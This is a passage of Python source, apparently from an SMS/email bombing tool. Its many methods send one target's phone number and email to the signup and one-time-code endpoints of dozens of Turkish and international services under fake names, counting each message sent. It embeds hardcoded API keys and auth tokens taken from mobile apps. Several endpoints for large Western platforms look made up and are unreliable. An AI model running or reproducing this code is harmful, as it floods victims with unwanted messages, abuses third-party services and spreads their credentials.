            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def AmazonTR(self):
        try:
            url = "https://www.amazon.com.tr/ap/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","name":"Ali","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Spotify(self):
        try:
            url = "https://www.spotify.com/api/signup"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","display_name":"User","phone":f"90{self.phone}","consent":True}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Netflix(self):
        try:
            url = "https://www.netflix.com/api/signup"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Discord(self):
        try:
            url = "https://discord.com/api/v9/auth/register"
            r = self.session.post(url, json={"email":self.mail,"username":f"user_{randint(1000,9999)}","password":"Password123","consent":True,"phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Instagram(self):
        try:
            url = "https://www.instagram.com/api/v1/web/accounts/web_create_ajax/attempt/"
            r = self.session.post(url, data={"email":self.mail,"username":f"user_{randint(1000,9999)}","password":"Password123","phone_number":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Facebook(self):
        try:
            url = "https://www.facebook.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}","first_name":"Ahmet","last_name":"Yilmaz"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Twitter(self):
        try:
            r = self.session.get("https://api.twitter.com/1.1/account/verify_credentials.json", headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Telegram(self):
        try:
            url = "https://telegram.org/api/register"
            r = self.session.post(url, data={"phone":f"90{self.phone}","email":self.mail}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def WhatsApp(self):
        try:
            url = "https://www.whatsapp.com/api/register"
            r = self.session.post(url, data={"phone":f"90{self.phone}","email":self.mail}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def TikTok(self):
        try:
            url = "https://www.tiktok.com/api/v1/auth/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Snapchat(self):
        try:
            url = "https://accounts.snapchat.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Pinterest(self):
        try:
            url = "https://www.pinterest.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def LinkedIn(self):
        try:
            url = "https://www.linkedin.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Reddit(self):
        try:
            url = "https://www.reddit.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Tumblr(self):
        try:
            url = "https://www.tumblr.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Twitch(self):
        try:
            url = "https://www.twitch.tv/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Github(self):
        try:
            url = "https://github.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def GitLab(self):
        try:
            url = "https://gitlab.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Bitbucket(self):
        try:
            url = "https://bitbucket.org/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Slack(self):
        try:
            url = "https://slack.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Dropbox(self):
        try:
            url = "https://www.dropbox.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Google(self):
        try:
            url = "https://accounts.google.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Microsoft(self):
        try:
            url = "https://signup.live.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Yahoo(self):
        try:
            url = "https://login.yahoo.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Apple(self):
        try:
            url = "https://appleid.apple.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Samsung(self):
        try:
            url = "https://account.samsung.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Huawei(self):
        try:
            url = "https://id.huawei.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Xiaomi(self):
        try:
            url = "https://account.xiaomi.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Uber(self):
        try:
            url = "https://auth.uber.com/api/v1/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Booking(self):
        try:
            url = "https://www.booking.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Airbnb(self):
        try:
            url = "https://www.airbnb.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Bumble(self):
        try:
            url = "https://bumble.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Tinder(self):
        try:
            url = "https://api.gotinder.com/v1/auth/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Onlyfans(self):
        try:
            url = "https://onlyfans.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Patreon(self):
        try:
            url = "https://www.patreon.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Etsy(self):
        try:
            url = "https://www.etsy.com/api/v1/users/register"
            r = self.session.post(url, data={"email":self.mail,"password":"Password123","phone":f"90{self.phone}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Kigili(self):
        try:
            url = "https://www.kigili.com/users/registration/"
            r = self.session.post(url, data={"first_name":"Memati","last_name":"Bas","email":self.mail,"phone":"0"+self.phone,"password":"nwejkfıower32","confirm":"true","kvkk":"true","next":""}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code == 202: self.adet += 1
        except: pass
    def Bim(self):
        try:
            r = self.session.post("https://bim.veesk.net:443/service/v1.0/account/login", json={"phone":self.phone}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Sok(self):
        try:
            r = self.session.post("https://api.ceptesok.com:443/api/users/sendsms", json={"mobile_number":self.phone,"token_type":"register_token"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Migros(self):
        try:
            r = self.session.post("https://rest.migros.com.tr:443/sanalmarket/users/login/otp", json={"phoneNumber":self.phone}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def A101(self):
        try:
            r = self.session.post("https://www.a101.com.tr:443/users/otp-login/", json={"phone":"0"+self.phone,"next":"/a101-kapida"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Sakasu(self):
        try:
            r = self.session.post("https://www.sakasu.com.tr:443/app/api_register/step1", data={"phone":"0"+self.phone}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Zarinplus(self):
        try:
            r = self.session.post("https://api.zarinplus.com/user/zarinpal-login", json={"phone_number":"90"+self.phone}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Coregap(self):
        try:
            r = self.session.post(f"https://core.gap.im/v1/user/add.json?mobile=90{self.phone}", timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Icq(self):
        try:
            url = f"https://u.icq.net:443/api/v90/smsreg/requestPhoneValidation.php?client=icq&f=json&k=gu19PNBblQjCdbMU&locale=en&msisdn=%2B90{self.phone}&platform=ios&r=796356153&smsFormatType=human"
            r = self.session.post(url, headers={"User-Agent":"ICQ iOS #no_user_id# gu19PNBblQjCdbMU 23.1.1(124106) 15.7.7 iPhone9,4"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Rentiva(self):
        try:
            r = self.session.post("https://rentiva.com:443/api/Account/Login", json={"phone":self.phone,"type":1}, headers={"Content-Type":"application/json","User-Agent":"Mozilla/5.0 (iPhone; CPU iPhone OS 15_6_1 like Mac OS X)"}, timeout=self.req_timeout)
            if r.status_code in [200,201,202]: self.adet += 1
        except: pass
    def Loncamarket(self):
        try:
            r = self.session.post("https://www.loncamarket.com/lid/identity/sendconfirmationcode", json={"Address":self.phone,"ConfirmationType":0}, timeout=self.req_timeout)
            if r.status_code in [200,201,202]: self.adet += 1
        except: pass
    def Tazi(self):
        try:
            r = self.session.post("https://mobileapiv2.tazi.tech:443/C08467681C6844CFA6DA240D51C8AA8C/uyev2/smslogin", json={"cep_tel":self.phone,"cep_tel_ulkekod":"90"}, headers={"Authorization":"Basic dGF6aV91c3Jfc3NsOjM5NTA3RjI4Qzk2MjRDQ0I4QjVBQTg2RUQxOUE4MDFD","Content-Type":"application/json;charset=utf-8"}, timeout=self.req_timeout)
            if r.status_code in [200,201,202]: self.adet += 1
        except: pass
    def Heyscooter(self):
        try:
            url = f"https://heyapi.heymobility.tech:443/V14//api/User/ActivationCodeRequest?organizationId=9DCA312E-18C8-4DAE-AE65-01FEAD558739&phonenumber={self.phone}&requestid=18bca4e4-2f45-41b0-b054-3efd5b2c9c57-20230730&territoryId=738211d4-fd9d-4168-81a6-b7dbf91170e9"
            r = self.session.post(url, timeout=self.req_timeout)
            if r.status_code in [200,201,202]: self.adet += 1
        except: pass
    def Ipragaz(self):
        try:
            r = self.session.post("https://ipapp.ipragaz.com.tr:443/ipragazmobile/v2/ipragaz-b2c/ipragaz-customer/mobile-register-otp",
                json={"birthDate":"2/7/2000","carPlate":"31 ABC 31","name":"Memati Bas","phoneNumber":self.phone},
                headers={"Content-Type":"application/json","User-Agent":"ipragaz-mobile/1.3.9"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Happy(self):
        try:
            r = self.session.post("https://www.happy.com.tr:443/index.php?route=account/register/verifyPhone",
                data={"telephone":self.phone},
                headers={"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8","X-Requested-With":"XMLHttpRequest"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def KuryemGelsin(self):
        try:
            r = self.session.post("https://api.kuryemgelsin.com:443/tr/api/users/registerMessage/", json={"phoneNumber":self.phone,"phone_country_code":"+90"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Taksim(self):
        try:
            r = self.session.post("https://service.taksim.digital/services/PassengerRegister/Register",
                json={"countryPhoneCode":"+90","name":"Memati","phoneNo":self.phone,"surname":"Bas"},
                headers={"Content-Type":"application/json; charset=utf-8","Token":"gcAvCfYEp7d//rR5A5vqaFB/Ccej7O+Qz4PRs8LwT4E="}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def ToptanTeslim(self):
        try:
            r = self.session.post("https://toptanteslim.com:443/Services/V2/MobilServis.aspx",
                json={"ISLEM":"KayitOl","TELEFON":self.phone,"EPOSTA":self.mail,"KULLANICI_ADI":"Memati","KULLANICI_SOYADI":"Bas","SEHIR":"İSTANBUL","ILCE":"BAŞAKŞEHİR"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Starbucks(self):
        try:
            r = self.session.post("https://auth.sbuxtr.com:443/signUp",
                json={"allowEmail":True,"allowSms":True,"deviceId":"31","email":self.mail,"firstName":"Memati","lastName":"Bas","password":"31ABC..abc31","phoneNumber":self.phone,"preferredName":"Memati"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def BodrumBelediyesi(self):
        try:
            r = self.session.post("https://gandalf.orwi.app:443/api/user/requestOtp",
                json={"gsm":"+90"+self.phone,"source":"orwi"},
                headers={"Apikey":"Ym9kdW0tYmVsLTMyNDgyxLFmajMyNDk4dDNnNGg5xLE4NDNoZ3bEsXV1OiE","Content-Type":"application/json"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Clickme(self):
        try:
            r = self.session.post("https://mobile-gateway.clickmelive.com:443/api/v2/authorization/code",
                json={"phone":self.phone},
                headers={"Authorization":"apiKey 617196fc65dc0778fb59e97660856d1921bef5a092bb4071f3c071704e5ca4cc","Content-Type":"application/json"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def NaosstarsShop(self):
        try:
            r = self.session.post("https://shop.naosstars.com/users/register/",
                json={"email":self.mail,"first_name":"Memati","last_name":"Bas","password":"nwejkDsOpOJıower32.","date_of_birth":"1975-12-31","phone":"0"+self.phone,"gender":"male","kvkk":"true","contact":"true","confirm":"true"}, timeout=self.req_timeout)
            if r.status_code in [200,201,202]: self.adet += 1
        except: pass
    def Englishhome(self):
        try:
            url = "https://www.englishhome.com:443/api/member/sendOtp"
            headers = {"User-Agent":"Mozilla/5.0","Accept":"*/*","Referer":"https://www.englishhome.com/","Content-Type":"application/json","Origin":"https://www.englishhome.com"}
            r = self.session.post(url, headers=headers, json={"Phone":self.phone,"XID":""}, timeout=self.req_timeout)
            if r.json().get("isError") is False:
                self._ok("Englishhome")
            else:
                self._fail("Englishhome")
        except Exception:
            self._fail("Englishhome")

    def Suiste(self):
        try:
            r = self.session.post("https://suiste.com:443/api/auth/code",
                data={"action":"register","device_id":"2390ED28-075E-465A-96DA-DFE8F84EB330","full_name":"Memati Bas","gsm":self.phone,"is_advertisement":"1","is_contract":"1","password":"31MeMaTi31"},
                headers={"Content-Type":"application/x-www-form-urlencoded; charset=utf-8","User-Agent":"suiste/1.7.11"}, timeout=self.req_timeout)
            if r.json().get("code") == "common.success": self.adet += 1
        except: pass
    def KimGb(self):
        try:
            r = self.session.post("https://3uptzlakwi.execute-api.eu-west-1.amazonaws.com:443/api/auth/send-otp",
                json={"msisdn":f"90{self.phone}"}, timeout=self.req_timeout)
            if r.status_code == 200:
                self._ok("KimGb")
            else:
                self._fail("KimGb")
        except Exception:
            self._fail("KimGb")

    def Evidea(self):
        try:
            r = self.session.post("https://www.evidea.com:443/users/register/",
                data={"first_name":"Memati","last_name":"Bas","email":self.mail,"email_allowed":"false","sms_allowed":"true","password":"31ABC..abc31","phone":"0"+self.phone,"confirm":"true"}, timeout=self.req_timeout)
            if r.status_code == 202: self.adet += 1
        except: pass
    def Ucdortbes(self):
        try:
            r = self.session.post("https://api.345dijital.com:443/api/users/register", json={"email":"","name":"Memati","phoneNumber":"+90"+self.phone,"surname":"Bas"}, timeout=self.req_timeout)
            if r.json().get("error") != "E-Posta veya telefon zaten kayıtlı!": self.adet += 1
        except: pass
    def TiklaGelsin(self):
        try:
            query = {"operationName":"GENERATE_OTP","query":"mutation GENERATE_OTP($phone: String, $challenge: String, $deviceUniqueId: String) {\ngenerateOtp(phone: $phone, challenge: $challenge, deviceUniqueId: $deviceUniqueId)\n}\n","variables":{"challenge":"3d6f9ff9-86ce-4bf3-8ba9-4a85ca975e68","deviceUniqueId":"720932D5-47BD-46CD-A4B8-086EC49F81AB","phone":"+90"+self.phone}}
            r = self.session.post("https://svc.apps.tiklagelsin.com:443/user/graphql", json=query, timeout=self.req_timeout)
            if r.json().get("data", {}).get("generateOtp") == True: self.adet += 1
        except: pass
    def Naosstars(self):
        try:
            r = self.session.post("https://api.naosstars.com:443/api/smsSend/9c9fa861-cc5d-43b0-b4ea-1b541be15350", json={"telephone":"+90"+self.phone,"type":"register"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Koton(self):
        try:
            r = self.session.post("https://www.koton.com:443/users/register/",
                data={"first_name":"Memati","last_name":"Bas","email":self.mail,"password":"31ABC..abc31","phone":"0"+self.phone,"confirm":"true","sms_allowed":"true","email_allowed":"true","date_of_birth":"1993-07-02","call_allowed":"true"}, timeout=self.req_timeout)
            if r.status_code == 202: self.adet += 1
        except: pass
    def Hayatsu(self):
        try:
            r = self.session.post("https://api.hayatsu.com.tr:443/api/SignUp/SendOtp", data={"mobilePhoneNumber":self.phone,"actionType":"register"}, timeout=self.req_timeout)
            if r.json().get("is_success") == True: self.adet += 1
        except: pass
    def Hizliecza(self):
        try:
            r = self.session.post("https://prod.hizliecza.net:443/mobil/account/sendOTP", json={"otpOperationType":1,"phoneNumber":"+90"+self.phone}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Metro(self):
        try:
            url = "https://mobile.metro-tr.com:443/api/mobileAuth/validateSmsSend"
            headers = {"Accept":"*/*","Content-Type":"application/json; charset=utf-8","Applicationversion":"2.4.1","Applicationplatform":"2","User-Agent":"Metro Turkiye/2.4.1 (com.mcctr.mobileapplication; build:4; iOS 15.8.3) Alamofire/4.9.1"}
            r = self.session.post(url, headers=headers, json={"methodType":"2","mobilePhoneNumber":self.phone}, timeout=self.req_timeout)
            if r.json().get("status") == "success":
                self._ok("Metro")
            else:
                self._fail("Metro")
        except Exception:
            self._fail("Metro")

    def File(self):
        try:
            r = self.session.post("https://api.filemarket.com.tr:443/v1/otp/send", json={"mobilePhoneNumber":"90"+self.phone}, timeout=self.req_timeout)
            if r.json().get("responseType") == "SUCCESS": self.adet += 1
        except: pass
    def Akasya(self):
        try:
            r = self.session.post("https://akasyaapi.poilabs.com:443/v1/en/sms", json={"phone":self.phone}, timeout=self.req_timeout)
            if r.json().get("result") == "SMS sended succesfully!": self.adet += 1
        except: pass
    def Akbati(self):
        try:
            r = self.session.post("https://akbatiapi.poilabs.com:443/v1/en/sms", json={"phone":self.phone}, timeout=self.req_timeout)
            if r.json().get("result") == "SMS sended succesfully!": self.adet += 1
        except: pass
    def Komagene(self):
        try:
            url = "https://gateway.komagene.com.tr:443/auth/auth/smskodugonder"
            headers = {"User-Agent":"Mozilla/5.0","Accept":"*/*","Referer":"https://www.komagene.com.tr/","Anonymousclientid":"0dbf392b-ab10-48b3-5cda-31f3c19816e6","Firmaid":"32","Content-Type":"application/json","Origin":"https://www.komagene.com.tr"}
            r = self.session.post(url, headers=headers, json={"FirmaId":32,"Telefon":self.phone}, timeout=self.req_timeout)
            if r.json().get("Success") is True:
                self._ok("Komagene")
            else:
                self._fail("Komagene")
        except Exception:
            self._fail("Komagene")

    def Porty(self):
        try:
            r = self.session.post("https://panel.porty.tech:443/api.php?",
                json={"job":"start_login","phone":self.phone},
                headers={"Token":"q2zS6kX7WYFRwVYArDdM66x72dR6hnZASZ","Content-Type":"application/json; charset=UTF-8"}, timeout=self.req_timeout)
            if r.json().get("status") == "success": self.adet += 1
        except: pass
    def Tasdelen(self):
        try:
            r = self.session.post("https://tasdelen.sufirmam.com:3300/mobile/send-otp", json={"phone":self.phone}, timeout=self.req_timeout)
            if r.json().get("result") == True: self.adet += 1
        except: pass
    def Uysal(self):
        try:
            r = self.session.post("https://api.uysalmarket.com.tr:443/api/mobile-users/send-register-sms", json={"phone_number":self.phone}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Yapp(self):
        try:
            url = "https://yapp.com.tr:443/api/mobile/v1/register"
            headers = {"Accept":"application/json","Content-Type":"application/json","X-Content-Language":"en","User-Agent":"YappApp/1.1.5 (iPhone; iOS 15.8.3; Scale/3.00)"}
            r = self.session.post(url, headers=headers, json={"app_version":"1.1.5","code":"tr","device_model":"iPhone8,5","device_name":"Memati","device_type":"I","device_version":"15.8.3","email":self.mail,"firstname":"Memati","is_allow_to_communication":"1","language_id":"2","lastname":"Bas","phone_number":self.phone,"sms_code":""}, timeout=self.req_timeout)
            if r.status_code == 200:
                self._ok("Yapp")
            else:
                self._fail("Yapp")
        except Exception:
            self._fail("Yapp")

    def YilmazTicaret(self):
        try:
            formatted = f"0 ({self.phone[:3]}) {self.phone[3:6]} {self.phone[6:8]} {self.phone[8:]}"
            r = self.session.post("https://app.buyursungelsin.com:443/api/customer/form/checkx",
                data={"fonksiyon":"customer/form/checkx","method":"POST","telephone":formatted,"token":"d7841d399a16d0060d3b8a76bf70542e"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Beefull(self):
        try:
            self.session.post("https://app.beefull.io:443/api/inavitas-access-management/signup",
                json={"email":self.mail,"firstName":"Memati","language":"tr","lastName":"Bas","password":"123456","phoneCode":"90","phoneNumber":self.phone,"tenant":"beefull","username":self.mail}, timeout=self.req_timeout)
            r = self.session.post("https://app.beefull.io:443/api/inavitas-access-management/sms-login",
                json={"phoneCode":"90","phoneNumber":self.phone,"tenant":"beefull"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Dominos(self):
        try:
            url = "https://frontend.dominos.com.tr:443/api/customer/sendOtpCode"
            headers = {"Content-Type":"application/json;charset=utf-8","Accept":"application/json, text/plain, */*","Appversion":"IOS-7.1.0","User-Agent":"Dominos/7.1.0 CFNetwork/1335.0.3.4 Darwin/21.6.0","Servicetype":"CarryOut"}
            r = self.session.post(url, headers=headers, json={"email":self.mail,"isSure":False,"mobilePhone":self.phone}, timeout=self.req_timeout)
            if r.json().get("isSuccess") is True:
                self._ok("Dominos")
            else:
                self._fail("Dominos")
        except Exception:
            self._fail("Dominos")

    def Baydoner(self):
        try:
            r = self.session.post("https://crmmobil.baydoner.com:7004/Api/Customers/AddCustomerTemp",
                json={"AppVersion":"1.6.0","AreaCode":90,"City":"ADANA","CityId":1,"Email":self.mail,"Name":"Memati","PhoneNumber":self.phone,"Surname":"Bas","Password":"31ABC..abc31"}, timeout=self.req_timeout)
            if r.json().get("Control") == 1: self.adet += 1
        except: pass
    def Pidem(self):
        try:
            r = self.session.post("https://restashop.azurewebsites.net:443/graphql/",
                json={"query":"\nmutation ($phone: String) {\nsendOtpSms(phone: $phone) {\nresultStatus\nmessage\n}\n}\n","variables":{"phone":self.phone}}, timeout=self.req_timeout)
            if r.json().get("data", {}).get("sendOtpSms", {}).get("resultStatus") == "SUCCESS": self.adet += 1
        except: pass
    def Frink(self):
        try:
            r = self.session.post("https://api.frink.com.tr:443/api/auth/postSendOTP", json={"areaCode":"90","etkContract":True,"language":"TR","phoneNumber":"90"+self.phone}, timeout=self.req_timeout)
            if r.json().get("processStatus") == "SUCCESS": self.adet += 1
        except: pass
    def Bodrum(self):
        try:
            r = self.session.post("https://gandalf.orwi.app:443/api/user/requestOtp",
                json={"gsm":"+90"+self.phone,"source":"orwi"},
                headers={"Apikey":"Ym9kdW0tYmVsLTMyNDgyxLFmajMyNDk4dDNnNGg5xLE4NDNoZ3bEsXV1OiE","Content-Type":"application/json"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def KofteciYusuf(self):
        try:
            url = "https://gateway.poskofteciyusuf.com:1283/auth/auth/smskodugonder"
            headers = {"Content-Type":"application/json; charset=utf-8","Accept":"application/json","Ostype":"iOS","Appversion":"4.0.4.0","Firmaid":"82","User-Agent":"YemekPosMobil/53 CFNetwork/1335.0.3.4 Darwin/21.6.0"}
            r = self.session.post(url, headers=headers, json={"FireBaseCihazKey":None,"FirmaId":82,"GuvenlikKodu":None,"Telefon":self.phone}, timeout=self.req_timeout)
            if r.json().get("Success") is True:
                self._ok("KofteciYusuf")
            else:
                self._fail("KofteciYusuf")
        except Exception:
            self._fail("KofteciYusuf")

    def Little(self):
        try:
            r = self.session.post("https://api.littlecaesars.com.tr:443/api/web/Member/Register",
                json={"CampaignInform":True,"Email":self.mail,"InfoRegister":True,"IsLoyaltyApproved":True,"NameSurname":"Memati Bas","Password":"31ABC..abc31","Phone":self.phone,"SmsInform":True}, timeout=self.req_timeout)
            if r.status_code == 200 and r.json().get("status") == True: self.adet += 1
        except: pass
    def Orwi(self):
        try:
            r = self.session.post("https://gandalf.orwi.app:443/api/user/requestOtp",
                json={"gsm":"+90"+self.phone,"source":"orwi"},
                headers={"Apikey":"YWxpLTEyMzQ1MTEyNDU2NTQzMg","Content-Type":"application/json"}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Coffy(self):
        try:
            url = "https://user-api-gw.coffy.com.tr:443/user/signup"
            headers = {"Accept":"application/json, text/plain, */*","Content-Type":"application/json","Language":"tr","User-Agent":"coffy/5 CFNetwork/1335.0.3.4 Darwin/21.6.0"}
            r = self.session.post(url, headers=headers, json={"countryCode":"90","gsm":self.phone,"isKVKKAgreementApproved":True,"isUserAgreementApproved":True,"name":"Memati Bas"}, timeout=self.req_timeout)
            if r.status_code == 200:
                self._ok("Coffy")
            else:
                self._fail("Coffy")
        except Exception:
            self._fail("Coffy")

    def Hamidiye(self):
        try:
            r = self.session.post("https://bayi.hamidiye.istanbul:3400/hamidiyeMobile/send-otp", json={"isGuest":False,"phone":self.phone}, timeout=self.req_timeout)
            if r.json().get("result") == True: self.adet += 1
        except: pass
    def Money(self):
        try:
            url = "https://www.money.com.tr/Account/ValidateAndSendOTP"
